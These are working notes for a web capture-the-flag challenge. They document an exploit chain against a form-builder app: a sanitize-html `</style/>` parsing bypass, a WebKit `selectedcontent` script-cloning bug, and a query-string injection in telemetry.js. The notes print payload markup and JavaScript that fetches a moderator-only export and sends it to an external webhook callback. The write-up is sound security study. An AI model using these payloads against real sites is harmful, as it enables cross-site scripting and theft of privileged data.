# FormForge - working notes

Challenge: BackdoorCTF 2026, Web, 417 pts, 206 solves, author `burn`.
Target: `http://136.71.2.216:6011/`.
Flag: `flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}`

## Handout and pins

- `formforge` Express app + Playwright WebKit moderator bot.
- `package.json`: express `^5.3.0`, sanitize-html `2.17.5`, playwright `1.65.1`.
- `Dockerfile`: `node:20-slim`, runs `npm i express sanitize-html@2.17.5 --omit=dev`.
- Bot container: `mcr.microsoft.com/playwright:v1.65.1-jammy`, installs `playwright@1.65.1`.
- Local Playwright 1.65.1 browser: WebKit `2388`, version `27.2` (UA `Version/27.2 Safari/605.1.15`).
- Live `/forms/:id` CSP:
  `default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self'; style-src 'self'; base-uri 'none'; frame-src 'none'; child-src 'none'`.

## App flow

- `POST /api/forms` form field `markup` -> `sanitizeForm` -> stored under 12-hex id.
- `POST /forms/:id/report` -> pushes id into moderator queue.
- `GET /forms/:id` embeds sanitized markup in `<script type="application/json" id="form-data">`, escaping `<` as `\u003c`, then loads `preview.js`, `widget.js?label=Preview`, `telemetry.js?page=/forms/<id>`.
- `GET /moderator/export` requires cookie `ff_mod == MOD_TOKEN`, otherwise 404.
- Bot polls `/api/queue` every 3 s (with `ff_mod` cookie), opens `GET /forms/:id` in WebKit with `waitUntil: 'commit'`, waits 1500 ms, closes.
- `bot.js` keeps an in-memory `seen` set, so duplicate ids are ignored until the bot process restarts.

## Sanitizer bug: raw `<style>` + `</style/>`

- `sanitize.js`:
  `allowedTags: ['b','i','em','strong','a','p','br','h1','h2','h3','label','input','form','ul','ol','li','style']`,
  `allowedAttributes: {}`, `allowVulnerableTags: true`.
- sanitize-html 2.17.5 `nonTextTags` includes `style`; htmlparser2 enters special raw-text mode.
- htmlparser2 tokenizer `stateInSpecialTag` only ends `</style` when the next byte is `>` or whitespace. A slash does not close it.
- Browser HTML5 parser accepts `</style/>` as an end tag and closes the style element at that point.
- sanitize-html's `ontext` branch for allowed `style` does `result += text` with no escaping, so the bytes after `</style/>` are emitted verbatim although htmlparser2 saw them as text.
- Payload wrapper: `<style>x</style/>...live markup...</style>`.
- Related upstream fix: sanitize-html 2.17.6 addressed the same raw-text/solidus class for disallowed `textarea`/`xmp` (GHSA-jxwj-j7wr-gfrw). Do not claim 2.17.6 fixed this allowed-`style` path; the bypass here relies on `style` being allowlisted.
- Proof: `work/formforge/local` sanitizer tests and full exploit against local 2.17.5.

## preview.js defenses

- Parse into `<template>` via `tpl.innerHTML = JSON.parse(raw.textContent)`.
- Strip: `tpl.content.querySelectorAll('svg > script')` -> only direct SVG children removed.
- Assign `el.innerHTML = tpl.innerHTML` (second parse, live document).
- `sweep(el)` synchronously removes `iframe,frame,object,embed,frameset,portal`, recurses into shadow roots.
- `MutationObserver` on `{childList:true, subtree:true}` re-runs `sweep`, but only after mutations.
- Inline handlers and inline `<script>` are blocked by CSP (no `'unsafe-inline'`).
- `iframe srcdoc` inherits CSP and is not blocked by `frame-src 'none'`, but synchronous/microtask/1 ms removal prevents it from loading (`t21`, `t22`, `t31`, `t35`).
- `<use>` shadow-tree cloning was a dead end: `SVGUseElement::shouldCloneChild` excludes scripts and non-SVG/foreign content; earlier hits were light-DOM iframes.

## selectedcontent clone bug (WebKit r2388)

- The pinned WebKit build (r2388, rolled in Playwright 2026-11-02) has no script/frame filter in `HTMLOptionElement::cloneIntoSelectedContent`:

```cpp
void HTMLOptionElement::cloneIntoSelectedContent(HTMLSelectedContentElement& selectedContent)
{
    ...
    NodeVector newChildren;
    for (RefPtr child = firstChild(); child; child = child->nextSibling())
        newChildren.append(child->cloneNode(CloneSubtree::Yes));
    selectedContent.replaceChildrenWithoutValidityCheck(WTF::move(newChildren));
}
```

- Connection path in r2388:
  `HTMLSelectedContentElement::insertionSteps()` returns `NeedsPostConnectionSteps::Yes` ->
  `HTMLSelectedContentElement::postConnectionSteps()` ->
  `HTMLSelectElement::updateSelectedContent(HTMLSelectedContentElement&)` ->
  `HTMLSelectedContentElement::updateFromOption(option)` ->
  `HTMLOptionElement::cloneIntoSelectedContent(selectedContent)`.
- This happens synchronously while `el.innerHTML` connects the select/selectedcontent, before `sweep(el)` returns.
- `SVGScriptElement::cloneElementWithoutAttributesAndChildren` at this revision:
  `return SVGScriptElement::create(tagQName(), document, false, alreadyStarted());`
  So the clone has `parserInserted = false`; the parser-created SVG script in the option has not started (`alreadyStarted() == false`).
- On connection of the clone, `ScriptElement::postConnectionSteps()` sees `m_parserInserted == ParserInserted::No` and calls `prepareScript()`, loading the same-origin `href`. CSP allows `script-src 'self'`.
- The original script in `<option>` stays inert because it is parser-inserted (`parserInserted = true`).
- `preview.js` strips only direct `svg > script`, so put the SVG script under `<g>`:

```html
<select><button><selectedcontent></selectedcontent></button>
<option><svg><g><script href="/static/js/telemetry.js?page=..."></script></g></svg></option>
</select>
```

- Empirical `t61.js`: both option script and selectedcontent script count 1; `window.__sel = 1`; `scHTML` contains `<svg><g><script>window.__sel=1</script></g></svg>`.
- Empirical `t65.js` with plain `innerHTML`:
  - `<option><script>window.__a=1</script>` clones into selectedcontent but does not run (`a: 0`; HTMLScriptElement already started).
  - `<option><svg><script>window.__b=1</script></svg>` runs (`b: 1`), but preview.js's strip would remove direct `svg > script`.
  - `<option><svg><g><script>window.__c=1</script></g></svg>` survives and runs (`c: 1`).
  - The inline tests have no CSP; the real page only loads the same-origin external `href` because of CSP.

### Version/fix timeline

- Playwright 1.65.1 release published 2026-11-13; its `browsers.json` pins WebKit revision `2388` (rolled 2026-11-02).
- WebKit commit `5529239` (2026-11-07, bug 330330) added `pruneSelectedContentClone` after cloning to remove scripts, SVG scripts, frame/iframe/embed/object.
- WebKit commit `89594eb` (2026-12-02, bug 332569) changed to `cloneNodeWithSubtree(shouldCloneIntoSelectedContent)` filtering while cloning, and added the `shouldCloneIntoSelectedContent` filter.
- So `shouldCloneIntoSelectedContent` is a post-fix symbol; it is NOT in the vulnerable r2388 build. The initial source read of WebKit main misled the first draft; local DOM proof and the r2388 snapshot corrected it.

## telemetry.js gadget

- Server:

```js
app.get('/static/js/telemetry.js', (req, res) => {
  const page = String(req.query.page || '').replace(/"/g, '\\"');
  ...
  var __page="${page}";
```

- Only `"` is replaced with `\"`; backslash is not escaped.
- Set `page` raw query to `\";<js>//`. Server emits `var __page="\\";<js>//";` (the browser sees a literal backslash before the closing quote, so `<js>` executes).
- URL-encode the query value; use `pageParam = '\\";' + js + ';//'`.
- `widget.js` uses `JSON.stringify`, not useful.
- Working JS:

```js
fetch('/moderator/export')
  .then(r => r.text())
  .then(f => { location = '<callback>/?f=' + encodeURIComponent(f); });
```

- `connect-src 'self'` allows same-origin `fetch('/moderator/export')` with the bot's `ff_mod` cookie. External `fetch`/img would be blocked.
- No `navigate-to` directive; top-level `location` navigation leaves the page and sends the flag to the callback.
- Local `t62.js` under real CSP: title became `PWN_SELECTED`; only the expected telemetry requests and a CSP style warning appeared.
- Local `t63/t64.js`: `/?f=flag%7Blocal_test_placeholder%7D` received.

## Local lab

- App: `MOD_TOKEN=testmodtoken`, `FLAG=flag{local_test_placeholder}`, port `3999`, Express 5.3.0, sanitize-html 2.17.5.
- Browser: Playwright WebKit r2388.
- Successful `t64.js` run:

```text
payloadLength 349
commitMs 88 closedAt 1591
hits [
 {
  "url": "/?f=flag%7Blocal_test_placeholder%7D",
  "ms": 1167
 }
]
```

- Live bot emulation with `bot/bot.js` (`review`) also triggered the callback for form `c51a28ecbab5`.

## Live run

- Earlier live form id: `93448debe1c7`.
- Clean solver run form id: `5bd7fc00b1bc`.
- Callback IP: `136.71.2.216` (United States), UA Safari 27.2 / WebKit 605.1.15.
- Callback URL: `https://webhook.site/<webhook-token>?f=flag%7Bf0rmf0rge_s3l3ct3dc0nt3nt_mXSS%7D`.
- Flag: `flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}`.
- Local DNS returned a bad address for `webhook.site`; the solver first tries curl, then resolves through DoH (`cloudflare-dns.com/dns-query`) and retries with `curl --resolve webhook.site:443:<ip>`. Direct curl workaround used during research: `--resolve webhook.site:443:178.63.67.106`.
- `solve.py` was verified with `python -m py_compile`, `--help`, local callback listener, and a live webhook run.

## Dead ends / false starts

- Inline HTML/SVG `<script>`: parser-inserted and inert; inline execution blocked by CSP.
- Direct `<svg><script href=...>`: inert until cloned, and preview.js strips direct `svg > script`.
- `<option><script>` direct child: cloned into `<selectedcontent>` but did not execute in `t65.js` (HTML script already started). SVG script clone executes.
- `iframe srcdoc`: executes only if left in DOM past current task; `sweep(el)` and MutationObserver removal are synchronous/microtask fast enough. `frame-src 'none'` is not the barrier.
- `svg > use` shadow clone: excludes script/foreign content.
- `style` with CSS url/exfiltration: `img-src 'self'` / `style-src 'self'`, and we already have an external script gadget.
- `<meta http-equiv=refresh>` / navigation exfil without script: cannot read `/moderator/export` body first.
- MutationObserver timing races: selectedcontent clone runs synchronously inside `el.innerHTML`, before `sweep(el)` and observer callbacks.
- Do not trust post-2026-11-07 WebKit main source when reasoning about this challenge; use the r2388 code path.

## Files (writeups/formforge)

- `writeup.md`: final writeup.
- `solve.py`: payload builder, form upload/report, local listener and webhook.site poller.
- `solve_out.txt`: live solve output with token redacted.
- `local_out.txt`: real `node t64.js` local proof output.
- `recon_out.txt`, `preview_out.txt`, `dom_out.txt`: inputs for terminal-card screenshots.
- `make_shots.py`: renders `01-recon.png`, `02-preview.png`, `04-dom.png`, `07-local.png`, `08-solve.png`.
- `make_site_shots.py`: annotates the real WebKit site screenshots into `09-site-compose.png` and `10-site-preview.png`.
- `make_figs.py`: renders `03-mxss.png`, `05-clone-path.png`, `06-exploit-flow.png`.
- `assets/`: all ten figures referenced by `writeup.md`.

## Local research files (work/formforge)

- `local/shot_site.js`, `local/shot_preview.js`: capture real WebKit screenshots of the local lab Compose and Preview pages into `local/site_raw/`.
- `local/t61.js`: selectedcontent DOM clone proof.
- `local/t62.js`: CSP + telemetry gadget title proof.
- `local/t63.js`, `local/t64.js`: local fetch + callback, timing.
- `local/t65.js`: direct HTML vs SVG vs nested SVG selectedcontent clone comparison.
- `local/live_submit.js`: earlier live submission helper.
- `local/live_form_id.txt`: earlier live form id.
- `wk_HTMLOptionElement.cpp` and the other `wk_*.cpp` files are current WebKit main, useful for current architecture but not the exact r2388 filtering behavior.
- `PROGRESS.md`: full research log.
